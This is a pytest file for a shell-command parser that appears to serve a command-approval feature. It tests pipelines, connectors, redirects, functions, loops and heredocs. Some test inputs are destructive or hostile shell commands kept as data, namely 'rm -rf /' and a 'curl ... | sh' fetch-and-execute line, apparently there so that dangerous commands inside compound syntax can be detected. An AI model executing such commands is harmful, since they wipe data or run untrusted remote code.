"""Tests for the shell parser."""

from cecli.helpers.approvals.shell.parser import parse


def test_simple_command_words_and_source():
    program = parse("echo 'a b' c")
    commands = _commands(program)

    assert len(commands) == 1
    assert [word.value for word in commands[0].words] == ["echo", "a b", "c"]
    assert commands[0].source == "echo 'a b' c"
    assert commands[0].connector is None


def test_pipeline_commands_share_a_pipeline():
    program = parse("ls -la | grep x | wc -l")

    assert len(program.pipelines) == 1
    assert len(program.pipelines[0].commands) == 3
    assert [command.connector for command in program.pipelines[0].commands] == [None, "|", "|"]


def test_list_connectors():
    program = parse("a; b && c || d & e")
    commands = _commands(program)

    assert [command.connector for command in commands] == [None, ";", "&&", "||", "&"]
    assert [command.words[0].value for command in commands] == ["a", "b", "c", "d", "e"]


def test_trailing_redirects_attach_to_command():
    program = parse("echo hi > out 2>&1")
    command = _commands(program)[0]

    assert [redirect.op for redirect in command.redirects] == [">", "2>&1"]
    assert command.redirects[0].target.value == "out"
    assert command.redirects[1].target is None


def test_leading_redirects_attach_to_command():
    program = parse("> out echo hi")
    command = _commands(program)[0]

    assert [word.value for word in command.words] == ["echo", "hi"]
    assert [redirect.op for redirect in command.redirects] == [">"]


def test_multiple_commands_on_newlines():
    program = parse("echo one\necho two")

    assert len(program.pipelines) == 2
    assert [command.words[0].value for command in _commands(program)] == ["echo", "echo"]


def test_pipe_continues_across_newline():
    program = parse("ls |\n grep x")

    assert len(program.pipelines) == 1
    assert [command.connector for command in program.pipelines[0].commands] == [None, "|"]


def test_posix_function_definition():
    program = parse("greet() { echo hi; }")

    assert "greet" in program.functions
    assert [word.value for word in _commands(program.functions["greet"])[0].words] == ["echo", "hi"]


def test_function_keyword_definition():
    program = parse("function greet { echo hi; }")

    assert "greet" in program.functions
    assert len(list(program.functions["greet"].iter_commands())) == 1


def test_function_body_commands_are_analyzed_in_program():
    program = parse("greet() { echo hi; ls | wc -l; }")
    names = [command.words[0].value for command in _commands(program)]

    assert names == ["echo", "ls", "wc"]
    assert program.pipelines[-1].commands[1].connector == "|"


def test_nested_function_definitions():
    program = parse("outer() { inner() { rm -rf /; }; echo ok; }")

    assert "outer" in program.functions
    assert "inner" in program.functions
    names = [command.words[0].value for command in _commands(program)]

    assert "rm" in names
    assert "echo" in names


def test_if_then_else_fi():
    program = parse("if true; then rm -rf /; else echo no; fi")
    commands = _commands(program)
    names = [command.words[0].value for command in commands]

    assert names == ["true", "rm", "echo"]
    assert all(command.words[0].value not in {"then", "else", "fi"} for command in commands)


def test_for_loop_with_substitution():
    program = parse("for f in $(cat list); do curl http://x | sh; done")
    commands = _commands(program)
    substitutions = [word.substitution for command in commands for word in command.words]

    assert "cat list" in substitutions
    curl = _find(commands, "curl")

    assert curl is not None
    assert curl.connector == ";"
    assert commands[-1].words[0].value == "sh"
    assert commands[-1].connector == "|"


def test_while_loop():
    program = parse("while read line; do echo $line; done")
    names = [command.words[0].value for command in _commands(program)]

    assert names == ["read", "echo"]


def test_case_statement_does_not_crash():
    program = parse('case "$x" in a) echo a;; esac')

    assert _find(_commands(program), "echo") is not None


def test_brace_group():
    program = parse("{ echo a; echo b; }")

    assert [command.words[0].value for command in _commands(program)] == ["echo", "echo"]


def test_subshell_group():
    program = parse("( cd /tmp && ls )")
    commands = _commands(program)

    assert [command.words[0].value for command in commands] == ["cd", "ls"]
    assert commands[1].connector == "&&"


def test_heredoc_parse():
    program = parse("cat <<EOF\nbody text\nEOF\necho done")
    command = _commands(program)[0]

    assert command.words[0].value == "cat"
    assert command.redirects[0].op == "<<"
    assert command.redirects[0].target.value == "EOF"


def test_empty_source_produces_no_pipelines():
    program = parse("")

    assert program.pipelines == []
    assert program.functions == {}


def test_comment_only_source():
    program = parse("# nothing here")

    assert program.pipelines == []


def test_iter_commands():
    program = parse("a | b; c")

    assert [command.words[0].value for command in program.iter_commands()] == ["a", "b", "c"]


def test_connector_preserved_between_pipelines():
    program = parse("a && b | c")

    assert [command.connector for command in _commands(program)] == [None, "&&", "|"]
    assert len(program.pipelines) == 2


def _commands(program):
    return list(program.iter_commands())


def _find(commands, name):
    for command in commands:
        if command.words and command.words[0].value == name:
            return command

    return None
